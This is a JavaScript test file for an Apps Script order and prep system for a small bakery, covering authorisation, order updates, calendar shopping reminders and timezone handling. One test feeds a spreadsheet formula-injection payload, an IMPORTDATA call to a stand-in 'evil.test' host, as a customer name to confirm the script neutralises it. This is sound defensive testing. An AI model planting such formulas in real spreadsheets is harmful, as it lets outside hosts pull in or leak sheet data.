import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import path from 'node:path';
import vm from 'node:vm';
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.join(__dirname, '..');
const GS_PATH = path.join(ROOT, 'apps-script', 'kitchen-prep.gs');

function createMockAppsScriptEnv({ nowDate = new Date(2026, 11, 24, 8, 30, 0) } = {}) {
  const sheets = new Map();
  const props = new Map([['API_TOKEN', 'test-secret-token-256bit']]);
  const events = [];
  const emails = [];
  let nextEventId = 1;

  function makeSheet(name) {
    const rows = [];
    const sheetObj = {
      name,
      rows,
      getName: () => name,
      getLastRow: () => rows.length,
      getLastColumn: () => (rows[0] ? rows[0].length : 0),
      getDataRange: () => ({
        getValues: () => rows.map((r) => [...r]),
      }),
      getRange: (r, c, numRows = 1, numCols = 1) => ({
        getValues: () => {
          const out = [];
          for (let i = 0; i < numRows; i++) {
            const row = rows[r - 1 + i] || [];
            out.push(row.slice(c - 1, c - 1 + numCols));
          }
          return out;
        },
        setValues: (vals) => {
          for (let i = 0; i < vals.length; i++) {
            while (rows.length <= r - 1 + i) rows.push([]);
            for (let j = 0; j < vals[i].length; j++) {
              rows[r - 1 + i][c - 1 + j] = vals[i][j];
            }
          }
        },
        setValue: (val) => {
          while (rows.length <= r - 1) rows.push([]);
          rows[r - 1][c - 1] = val;
        },
        setNumberFormat: () => {},
        setFontWeight: () => {},
        setDataValidation: () => {},
      }),
      appendRow: (arr) => {
        rows.push([...arr]);
      },
      setFrozenRows: () => {},
    };
    return sheetObj;
  }

  const spreadsheet = {
    getSpreadsheetTimeZone: () => 'Australia/Melbourne',
    getSheetByName: (name) => sheets.get(name) || null,
    insertSheet: (name) => {
      const s = makeSheet(name);
      sheets.set(name, s);
      return s;
    },
  };

  function makeEventObj(ev) {
    return {
      getId: () => ev.id,
      getTitle: () => ev.title,
      getDescription: () => ev.description,
      getStartTime: () => ev.start,
      setTitle: (t) => { ev.title = t; },
      setDescription: (d) => { ev.description = d; },
      addPopupReminder: (mins) => { ev.reminders.push(mins); },
      deleteEvent: () => { ev.deleted = true; },
    };
  }

  const calendar = {
    getEventById: (id) => {
      const ev = events.find((e) => e.id === id && !e.deleted);
      return ev ? makeEventObj(ev) : null;
    },
    getEvents: (start, end) =>
      events
        .filter((e) => !e.deleted && e.start >= start && e.start <= end)
        .map(makeEventObj),
    createEvent: (title, start, end, options = {}) => {
      const ev = {
        id: `evt_${nextEventId++}`,
        title,
        start,
        end,
        description: options.description || '',
        reminders: [],
        deleted: false,
      };
      events.push(ev);
      return makeEventObj(ev);
    },
  };

  const sandbox = {
    console,
    Date: class MockDate extends Date {
      constructor(...args) {
        if (args.length === 0) super(nowDate.getTime());
        else super(...args);
      }
      static now() {
        return nowDate.getTime();
      }
    },
    Logger: { log: () => {} },
    SpreadsheetApp: {
      getActiveSpreadsheet: () => spreadsheet,
      newDataValidation: () => ({
        requireValueInList: () => ({ setAllowInvalid: () => ({ build: () => ({}) }) }),
      }),
    },
    CalendarApp: {
      getCalendarById: () => calendar,
      getDefaultCalendar: () => calendar,
    },
    MailApp: {
      sendEmail: (opts) => {
        emails.push(opts);
      },
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (k) => (props.has(k) ? props.get(k) : null),
        setProperty: (k, v) => props.set(k, String(v)),
      }),
    },
    LockService: {
      getScriptLock: () => ({
        waitLock: () => {},
        releaseLock: () => {},
      }),
    },
    ContentService: {
      MimeType: { JSON: 'application/json' },
      createTextOutput: (text) => ({
        _text: text,
        setMimeType() { return this; },
        getContent() { return this._text; },
      }),
    },
    Utilities: {
      getUuid: () => '11111111-2222-3333-4444-555555555555',
      computeDigest: (_alg, str) => Array.from(Buffer.from(str)),
      DigestAlgorithm: { SHA_256: 'SHA_256' },
      base64EncodeWebSafe: (bytes) => Buffer.from(bytes).toString('base64url'),
      formatDate: (date, _tz, fmt) => {
        const y = date.getFullYear();
        const m = String(date.getMonth() + 1).padStart(2, '0');
        const d = String(date.getDate()).padStart(2, '0');
        if (fmt === 'yyyy-MM-dd') return `${y}-${m}-${d}`;
        return date.toISOString();
      },
    },
  };

  return { sandbox, sheets, props, events, emails };
}

async function loadAppsScript(opts) {
  const src = await fs.readFile(GS_PATH, 'utf8');
  const env = createMockAppsScriptEnv(opts);
  vm.createContext(env.sandbox);
  vm.runInContext(src, env.sandbox, { filename: 'kitchen-prep.gs' });
  return env;
}

test('build:static generates public/lib/prep.mjs, public/lib/kitchen-client.mjs, and syntactically valid apps-script/kitchen-prep.gs with zero real secrets', async () => {
  const prepPublic = await fs.readFile(path.join(ROOT, 'public', 'lib', 'prep.mjs'), 'utf8');
  const clientPublic = await fs.readFile(path.join(ROOT, 'public', 'lib', 'kitchen-client.mjs'), 'utf8');
  const gsSrc = await fs.readFile(GS_PATH, 'utf8');

  assert.ok(prepPublic.includes('buildPrepPlan'));
  assert.ok(clientPublic.includes('createKitchenClient'));
  assert.ok(gsSrc.includes('function buildPrepPlan'));
  assert.ok(gsSrc.includes('function doPost'));
  assert.ok(gsSrc.includes('function runDailyShoppingNudge'));
  assert.equal(gsSrc.includes('export function'), false);
  assert.equal(gsSrc.includes('export const'), false);
  assert.equal(gsSrc.includes('AKfycb'), false);
});

test('doPost rejects missing or wrong token with { ok: false, error: "Unauthorized" }', async () => {
  const { sandbox } = await loadAppsScript();
  sandbox.setupTemplateSheets();

  const resMissing = JSON.parse(
    sandbox.doPost({ postData: { contents: JSON.stringify({ action: 'sync' }) } }).getContent()
  );
  assert.equal(resMissing.ok, false);
  assert.equal(resMissing.error, 'Unauthorized');

  const resWrong = JSON.parse(
    sandbox.doPost({ postData: { contents: JSON.stringify({ action: 'sync', token: 'wrong-token' }) } }).getContent()
  );
  assert.equal(resWrong.ok, false);
  assert.equal(resWrong.error, 'Unauthorized');
});

test('doPost saveOrder creates a new order and updates an existing order in place by order_id even after rows are re-sorted', async () => {
  const { sandbox, sheets } = await loadAppsScript();
  sandbox.setupTemplateSheets();

  const post = (payload) =>
    JSON.parse(
      sandbox
        .doPost({
          postData: { contents: JSON.stringify({ token: 'test-secret-token-256bit', ...payload }) },
        })
        .getContent()
    );

  const created1 = post({
    action: 'saveOrder',
    customerName: 'Sarah',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
  });
  assert.equal(created1.ok, true);
  assert.ok(created1.orderId);

  const created2 = post({
    action: 'saveOrder',
    customerName: 'Raj',
    deliveryDate: '2026-12-28',
    items: [{ productKey: 'cannoli', flavourKey: 'rose', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Rose Cannolis',
  });
  assert.equal(created2.ok, true);

  // Simulate user re-sorting rows in Google Sheets (swap row 1 and row 2)
  const ordersSheet = sheets.get('Orders');
  const tmp = ordersSheet.rows[1];
  ordersSheet.rows[1] = ordersSheet.rows[2];
  ordersSheet.rows[2] = tmp;

  // Update Sarah's order in place by orderId
  const updated = post({
    action: 'saveOrder',
    orderId: created1.orderId,
    customerName: 'Sarah',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 12, unitMode: 'pieces' }],
    itemsSummary: '12 Mango Cannolis',
  });
  assert.equal(updated.ok, true);
  assert.equal(updated.orderId, created1.orderId);

  const synced = post({ action: 'sync' });
  assert.equal(synced.orders.length, 2);
  const sarah = synced.orders.find((o) => o.order_id === created1.orderId);
  const raj = synced.orders.find((o) => o.order_id === created2.orderId);
  assert.equal(sarah.items_summary, '12 Mango Cannolis');
  assert.equal(raj.items_summary, '6 Rose Cannolis');
});

test('doPost updateOrderStatus updates the exact row matching order_id', async () => {
  const { sandbox } = await loadAppsScript();
  sandbox.setupTemplateSheets();

  const post = (payload) =>
    JSON.parse(
      sandbox
        .doPost({
          postData: { contents: JSON.stringify({ token: 'test-secret-token-256bit', ...payload }) },
        })
        .getContent()
    );

  const created = post({
    action: 'saveOrder',
    customerName: 'Meera',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
  });
  const res = post({ action: 'updateOrderStatus', orderId: created.orderId, status: 'shopped' });
  assert.equal(res.ok, true);

  const synced = post({ action: 'sync' });
  assert.equal(synced.orders[0].status, 'shopped');
});

test('runDailyShoppingNudge bundles orders in [today, today+4] into an 11:00-11:30 AM Calendar event and sends co-primary email once', async () => {
  const { sandbox, sheets, events, emails } = await loadAppsScript({
    nowDate: new Date(2026, 11, 24, 8, 30, 0),
  });
  sandbox.setupTemplateSheets();

  // Configure notify_emails in Settings
  const settingsSheet = sheets.get('Settings');
  const emailRow = settingsSheet.rows.find((r) => r[0] === 'notify_emails');
  emailRow[1] = 'wife@example.com, husband@example.com';

  const post = (payload) =>
    JSON.parse(
      sandbox
        .doPost({
          postData: { contents: JSON.stringify({ token: 'test-secret-token-256bit', ...payload }) },
        })
        .getContent()
    );

  // Two orders for 2026-12-27 (3 days ahead) + one order too far out (2026-12-31)
  post({
    action: 'saveOrder',
    customerName: 'Sarah',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
  });
  post({
    action: 'saveOrder',
    customerName: 'Raj',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
  });
  post({
    action: 'saveOrder',
    customerName: 'Future',
    deliveryDate: '2026-12-31',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
  });

  sandbox.runDailyShoppingNudge();
  const activeEvents = events.filter((e) => !e.deleted);
  assert.equal(activeEvents.length, 1);
  assert.ok(activeEvents[0].title.includes('[CW-SHOP:2026-12-27]'));
  assert.equal(activeEvents[0].start.getHours(), 11);
  assert.equal(activeEvents[0].start.getMinutes(), 0);
  assert.ok(activeEvents[0].description.includes('Sarah'));
  assert.ok(activeEvents[0].description.includes('Raj'));
  assert.equal(emails.length, 1);

  // Second run with no changes should NOT duplicate event or email
  sandbox.runDailyShoppingNudge();
  assert.equal(events.filter((e) => !e.deleted).length, 1);
  assert.equal(emails.length, 1);
});

test('runDailyShoppingNudge creates a fresh event today if a new late order arrives after previous event is in the past', async () => {
  const { sandbox, events } = await loadAppsScript({
    nowDate: new Date(2026, 11, 25, 8, 30, 0),
  });
  sandbox.setupTemplateSheets();

  // Seed a past event from Dec 24 for delivery date 2026-12-27
  events.push({
    id: 'evt_past',
    title: 'Shopping: 2026-12-27 (1 order) [CW-SHOP:2026-12-27]',
    start: new Date(2026, 11, 24, 11, 0, 0),
    end: new Date(2026, 11, 24, 11, 30, 0),
    description: 'Old list\n[CW-SIG:old]',
    reminders: [30],
    deleted: false,
  });

  const post = (payload) =>
    JSON.parse(
      sandbox
        .doPost({
          postData: { contents: JSON.stringify({ token: 'test-secret-token-256bit', ...payload }) },
        })
        .getContent()
    );

  post({
    action: 'saveOrder',
    customerName: 'LateOrder',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
  });

  sandbox.runDailyShoppingNudge();
  const activeEvents = events.filter((e) => !e.deleted);
  // Should have created a fresh event on Dec 25 at 11:00
  const todayEv = activeEvents.find((e) => e.start.getDate() === 25 && e.start.getHours() === 11);
  assert.ok(todayEv, 'Expected a fresh 11:00 event on Dec 25');
  assert.ok(todayEv.description.includes('LateOrder'));
});

test('runDailyShoppingNudge deletes future [CW-SHOP:YYYY-MM-DD] event when all orders for that date are cancelled', async () => {
  const { sandbox, events } = await loadAppsScript({
    nowDate: new Date(2026, 11, 24, 8, 30, 0),
  });
  sandbox.setupTemplateSheets();

  const post = (payload) =>
    JSON.parse(
      sandbox
        .doPost({
          postData: { contents: JSON.stringify({ token: 'test-secret-token-256bit', ...payload }) },
        })
        .getContent()
    );

  const created = post({
    action: 'saveOrder',
    customerName: 'Sarah',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
  });

  sandbox.runDailyShoppingNudge();
  assert.equal(events.filter((e) => !e.deleted).length, 1);

  // Cancel the only order for 2026-12-27
  post({ action: 'updateOrderStatus', orderId: created.orderId, status: 'cancelled' });

  sandbox.runDailyShoppingNudge();
  assert.equal(events.filter((e) => !e.deleted).length, 0);
});

test('doPost saveOrder neutralizes spreadsheet formula injection in text fields', async () => {
  const { sandbox, sheets } = await loadAppsScript();
  sandbox.setupTemplateSheets();

  const post = (payload) =>
    JSON.parse(
      sandbox
        .doPost({
          postData: { contents: JSON.stringify({ token: 'test-secret-token-256bit', ...payload }) },
        })
        .getContent()
    );

  const res = post({
    action: 'saveOrder',
    customerName: '=IMPORTDATA("https://evil.test")',
    deliveryDate: '2026-12-27',
    items: [{ productKey: 'cannoli', flavourKey: 'mango', quantity: 6, unitMode: 'pieces' }],
    itemsSummary: '6 Mango Cannolis',
    rawText: '+61 400 123 456 wants 6 mango',
    notes: '- no nuts please',
  });
  assert.equal(res.ok, true);

  const row = sheets.get('Orders').rows[1];
  // Stored values must be neutralized with leading apostrophe so Sheets never evaluates formulas
  assert.equal(String(row[2]).startsWith("'="), true);
  assert.equal(String(row[7]).startsWith("'+"), true);
  assert.equal(String(row[8]).startsWith("'-"), true);
});

test('getTargetCalendar_ fails loudly on invalid non-primary calendar_id instead of silently falling back', async () => {
  const { sandbox, sheets } = await loadAppsScript();
  sandbox.setupTemplateSheets();
  // Override mock CalendarApp.getCalendarById to return null for bad ID
  sandbox.CalendarApp.getCalendarById = () => null;

  const settingsSheet = sheets.get('Settings');
  const calRow = settingsSheet.rows.find((r) => r[0] === 'calendar_id');
  calRow[1] = 'typo-invalid-calendar@group.calendar.google.com';

  assert.throws(() => sandbox.runDailyShoppingNudge(), /calendar_id.*typo-invalid-calendar/i);
});

test('readSheetObjects_ formats Date delivery_date using spreadsheet timezone via Utilities.formatDate', async () => {
  const { sandbox, sheets } = await loadAppsScript();
  sandbox.setupTemplateSheets();

  let formatDateCalledWithTz = null;
  const origFormatDate = sandbox.Utilities.formatDate;
  sandbox.Utilities.formatDate = (date, tz, fmt) => {
    formatDateCalledWithTz = tz;
    return origFormatDate(date, tz, fmt);
  };

  // Put a Date object into Orders.delivery_date
  sheets.get('Orders').appendRow([
    'ord_tz',
    '2026-12-24T00:00:00Z',
    'Kiran',
    new Date(2026, 11, 27, 0, 0, 0),
    'pending',
    '[]',
    '',
    '',
    '',
    '',
  ]);

  const res = JSON.parse(
    sandbox
      .doPost({
        postData: { contents: JSON.stringify({ token: 'test-secret-token-256bit', action: 'sync' }) },
      })
      .getContent()
  );
  assert.equal(res.ok, true);
  assert.equal(res.orders[0].delivery_date, '2026-12-27');
  assert.equal(formatDateCalledWithTz, 'Australia/Melbourne');
});
